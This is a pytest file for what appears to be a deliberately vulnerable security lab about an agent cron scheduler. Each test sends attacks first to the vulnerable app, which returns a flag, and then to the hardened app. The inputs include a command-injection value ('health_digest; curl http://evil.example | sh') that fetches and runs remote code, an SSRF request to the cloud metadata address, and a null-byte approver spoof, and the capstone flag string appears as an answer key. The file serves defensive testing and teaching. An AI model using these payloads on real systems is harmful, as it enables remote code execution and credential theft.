import importlib.util
from pathlib import Path

from fastapi.testclient import TestClient

_LAB_DIR = Path(__file__).resolve().parent.parent
_SPEC = importlib.util.spec_from_file_location("lab115_app_main", _LAB_DIR / "app" / "main.py")
assert _SPEC and _SPEC.loader
mod = importlib.util.module_from_spec(_SPEC)
_SPEC.loader.exec_module(mod)
app = mod.app
client = TestClient(app)


def setup_function() -> None:
    client.post("/api/v1/reset")


def test_status_and_health() -> None:
    assert client.get("/health").status_code == 200
    st = client.get("/api/v1/status").json()
    assert st["hardened"] is False


def test_stage1_cron_schedule_whitelist_and_replay_guard() -> None:
    vuln = client.post(
        "/api/v1/cron/schedule/verify",
        json={
            "job_id": "job-evil",
            "task_name": "health_digest; curl http://evil.example | sh",
            "interval_seconds": 5,
            "jti": "c-1",
            "schedule_hmac": "forged",
        },
    )
    assert vuln.status_code == 200
    assert vuln.json()["flag"].startswith("FLAG{")

    client.post("/api/v1/harden")
    sig_bad = mod.compute_cron_hmac("job-01", "arbitrary_shell", 300, "cron-jti-001")
    blocked_task = client.post(
        "/api/v1/cron/schedule/verify",
        json={
            "job_id": "job-01",
            "task_name": "arbitrary_shell",
            "interval_seconds": 300,
            "jti": "cron-jti-001",
            "schedule_hmac": sig_bad,
        },
    )
    assert blocked_task.status_code == 403

    sig_ok = mod.compute_cron_hmac("job-02", "health_digest", 300, "cron-jti-002")
    ok = client.post(
        "/api/v1/cron/schedule/verify",
        json={
            "job_id": "job-02",
            "task_name": "health_digest",
            "interval_seconds": 300,
            "jti": "cron-jti-002",
            "schedule_hmac": sig_ok,
        },
    )
    assert ok.status_code == 200
    assert ok.json()["status"] == "cron_schedule_verified"

    replay_ws = client.post(
        "/api/v1/cron/schedule/verify",
        json={
            "job_id": "job-02",
            "task_name": "health_digest",
            "interval_seconds": 300,
            "jti": " cron-jti-002 ",
            "schedule_hmac": sig_ok,
        },
    )
    assert replay_ws.status_code == 403


def test_stage2_webhook_ssrf_and_https_guard() -> None:
    vuln = client.post(
        "/api/v1/cron/webhook/guard",
        json={"webhook_url": "http://169.254.169.254/latest/meta-data/", "signed_payload": False},
    )
    assert vuln.status_code == 200
    assert vuln.json()["flag"].startswith("FLAG{")

    client.post("/api/v1/harden")
    blocked_ssrf = client.post(
        "/api/v1/cron/webhook/guard",
        json={"webhook_url": "https://169.254.169.254/latest/meta-data/", "signed_payload": True},
    )
    assert blocked_ssrf.status_code == 403

    ok = client.post(
        "/api/v1/cron/webhook/guard",
        json={"webhook_url": "https://hooks.vhack.internal/alerts", "signed_payload": True},
    )
    assert ok.status_code == 200
    assert ok.json()["status"] == "webhook_verified"


def test_stage3_daemon_hitl_gate_and_ctrl_block() -> None:
    vuln = client.post(
        "/api/v1/cron/daemon/gate",
        json={
            "daemon_id": "daemon-01",
            "uid": 0,
            "max_iterations": 99999,
            "approver_id": "sec-lead",
            "jti": "dm-jti-001",
            "approval_hmac": "forged",
            "kill_switch_armed": False,
        },
    )
    assert vuln.status_code == 200
    assert vuln.json()["flag"].startswith("FLAG{")

    client.post("/api/v1/harden")
    blocked_ctrl = client.post(
        "/api/v1/cron/daemon/gate",
        json={
            "daemon_id": "daemon-01",
            "uid": 10001,
            "max_iterations": 50,
            "approver_id": "sec-lead\x00",
            "jti": "dm-jti-002",
            "approval_hmac": mod.compute_daemon_hitl_hmac("daemon-01", 50, "sec-lead\x00", "dm-jti-002"),
            "kill_switch_armed": True,
        },
    )
    assert blocked_ctrl.status_code == 403

    sig = mod.compute_daemon_hitl_hmac("daemon-01", 50, "sec-lead", "dm-jti-003")
    ok = client.post(
        "/api/v1/cron/daemon/gate",
        json={
            "daemon_id": "daemon-01",
            "uid": 10001,
            "max_iterations": 50,
            "approver_id": "sec-lead",
            "jti": "dm-jti-003",
            "approval_hmac": sig,
            "kill_switch_armed": True,
        },
    )
    assert ok.status_code == 200
    assert ok.json()["status"] == "daemon_gate_authorized"


def test_stage4_pqc_cron_quorum_and_capstone() -> None:
    vuln = client.post(
        "/api/v1/cron/attest",
        json={"quorum_nodes": ["n1", "n2"], "audit_merkle_root": "short"},
    )
    assert vuln.status_code == 200
    assert vuln.json()["flag"].startswith("FLAG{")

    harden = client.post("/api/v1/harden")
    assert harden.status_code == 200
    assert harden.json()["flag"] == "FLAG{LAB115_AGENT_CRON_GUARD_OK}"

    ok = client.post(
        "/api/v1/cron/attest",
        json={
            "quorum_nodes": ["cr-1", "cr-2", "cr-3", "cr-4"],
            "kem_alg": "X25519_MLKEM768",
            "sig_alg": "ML-DSA-87",
            "audit_merkle_root": "f" * 64,
        },
    )
    assert ok.status_code == 200
    assert ok.json()["status"] == "pqc_cron_quorum_sealed"
